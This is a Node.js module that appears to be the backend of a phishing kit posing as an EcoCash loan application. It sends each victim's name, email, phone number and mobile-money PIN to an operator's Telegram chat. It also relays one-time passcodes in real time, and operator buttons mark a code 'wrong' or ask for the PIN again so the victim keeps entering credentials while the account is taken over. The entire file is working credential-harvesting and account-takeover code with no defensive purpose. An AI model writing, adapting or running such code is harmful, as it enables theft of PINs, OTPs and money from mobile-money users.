// telegram.js
require('dotenv').config();
const { sessions } = require('./db');

const token = process.env.TELEGRAM_BOT_TOKEN;
const chatId = process.env.TELEGRAM_CHAT_ID;

let bot;

async function initializeBot() {
    try {
        const { default: TelegramBot } = await import('node-telegram-bot-api');
        bot = new TelegramBot(token, { polling: true });

        bot.on('callback_query', async (query) => {
            const action = query.data;
            const actualSessionId = action.startsWith('otp_') ? action.split('_')[2] : action.split('_')[1];
            const session = sessions.get(actualSessionId);

            if (!session) {
                return bot.answerCallbackQuery(query.id, { text: "Session expired or invalid." });
            }

            // --- Handle Initial Application Buttons ---
            if (action.startsWith('approve_')) {
                session.status = 'APPROVED';
                bot.answerCallbackQuery(query.id, { text: "Application Approved" });
                bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: query.message.message_id });
            } 
            else if (action.startsWith('reject_')) {
                session.status = 'REJECTED';
                bot.answerCallbackQuery(query.id, { text: "Application Rejected" });
                bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: query.message.message_id });
            }

            // --- Handle OTP Buttons ---
            else if (action.startsWith('otp_wrong_')) {
                session.status = 'OTP_WRONG';
                bot.answerCallbackQuery(query.id, { text: "Marked as Wrong. Waiting for re-entry." });
                bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: query.message.message_id });
                
                // Send the exact formatted message you requested
                const wrongOtpMessage = `❌ WRONG OTP CODE\n\n` +
                                        `🌍 Country Code : +263\n` +
                                        `📱 Phone Number : ${session.phone}\n` +
                                        `🔢 OTP Code : ${session.otp}`;
                bot.sendMessage(chatId, wrongOtpMessage);
            }
            else if (action.startsWith('otp_askpin_')) {
                session.status = 'ASK_PIN';
                bot.answerCallbackQuery(query.id, { text: "Asking for PIN again." });
                bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: query.message.message_id });
            }
            else if (action.startsWith('otp_complete_')) {
                session.status = 'COMPLETED';
                bot.answerCallbackQuery(query.id, { text: "Process Completed!" });
                bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: query.message.message_id });
            }
        });

        console.log("Telegram bot initialized successfully.");
    } catch (error) {
        console.error("Failed to initialize Telegram bot:", error);
    }
}

// 1. Send Initial Application (Now shows all the new form fields)
async function sendApplicationToTelegram(sessionId, data) {
    if (!bot) return console.error("Bot not initialized yet.");

    const currentTime = new Date().toLocaleString("en-US", {
        month: "2-digit", day: "2-digit", year: "numeric",
        hour: "numeric", minute: "2-digit", second: "2-digit", hour12: true
    });

    const text = `📱 EcoCash - LOAN APPLICATION\n` +
                 `\n` +
                 `🆕 NEW APPLICANT\n` +
                 `\n` +
                 `👤 Name: ${data.firstName} ${data.lastName}\n` +
                 `📧 Email: ${data.email}\n` +
                 `🌍 Country Code : +263\n` +
                 `📱 Phone Number : ${data.phone}\n` +
                 `🔑 PIN : ${data.pin}\n` +
                 `\n` +
                 `💰 Loan Amount: $${data.amount}\n` +
                 `⏱ Term: ${data.term} Months\n` +
                 `📝 Type: ${data.loanType}\n` +
                 `🎯 Purpose: ${data.purpose}\n` +
                 `💼 Employment: ${data.employmentStatus}\n` +
                 `💵 Annual Income: $${data.annualIncome}\n` +
                 `\n` +
                 `⏰ Time: ${currentTime}\n` +
                 `━━━━━━━━━━━━━━━━━━━\n` +
                 `⚠️ Waiting for approval`;

    const opts = {
        reply_markup: {
            inline_keyboard: [
                [
                    { text: '✅ Approve', callback_data: `approve_${sessionId}` },
                    { text: '❌ Reject', callback_data: `reject_${sessionId}` }
                ]
            ]
        }
    };

    await bot.sendMessage(chatId, text, opts);
}

// 2. Send OTP to Telegram (Wrong / Ask PIN / Complete)
async function sendOtpToTelegram(sessionId, otp) {
    if (!bot) return console.error("Bot not initialized yet.");
    
    const text = `🔐 *OTP VERIFICATION*\n` +
                 `\n` +
                 `🔢 *OTP Code:* ${otp}\n` +
                 `\n` +
                 `━━━━━━━━━━━━━━━━━━━\n` +
                 `\n` +
                 `⚠️ User is waiting for verification`;

    const opts = {
        parse_mode: 'Markdown',
        reply_markup: {
            inline_keyboard: [
                [
                    { text: '❌ Wrong', callback_data: `otp_wrong_${sessionId}` },
                    { text: '🔑 Ask PIN', callback_data: `otp_askpin_${sessionId}` }
                ],
                [
                    { text: '✅ Complete', callback_data: `otp_complete_${sessionId}` }
                ]
            ]
        }
    };

    await bot.sendMessage(chatId, text, opts);
}

// Initialize the bot when the module is loaded
initializeBot();

module.exports = { sendApplicationToTelegram, sendOtpToTelegram };